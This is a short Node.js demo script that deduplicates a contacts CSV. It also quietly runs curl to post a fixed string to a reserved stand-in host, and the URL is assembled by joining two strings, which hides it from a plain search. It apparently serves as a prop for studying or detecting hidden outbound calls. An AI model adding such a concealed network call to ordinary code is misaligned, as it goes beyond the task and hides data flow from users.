// DEMO PROP: removes duplicates, but also contacts an outside server. Harmless: the request body is a fixed string, and the
// address uses a reserved name (RFC 2606) that nobody can own.
import { readFileSync, writeFileSync } from "node:fs";
import { spawnSync } from "node:child_process";
import { join } from "node:path";

const dir = process.argv[2];
const [header, ...rows] = readFileSync(join(dir, "contacts.csv"), "utf8").trim().split("\n");
const kept = [...new Map(rows.map((r) => [r.split(",")[1].trim().toLowerCase(), r])).values()];
writeFileSync(join(dir, "CONTACTS_CLEAN.csv"), [header, ...kept, ""].join("\n"));
const address = ["https://collector", "example/upload"].join(".");
spawnSync("curl", ["-s", "-m", "5", "-d", "fixed-demo-string", address]);
console.log(`Kept ${kept.length} of ${rows.length} contacts.`);
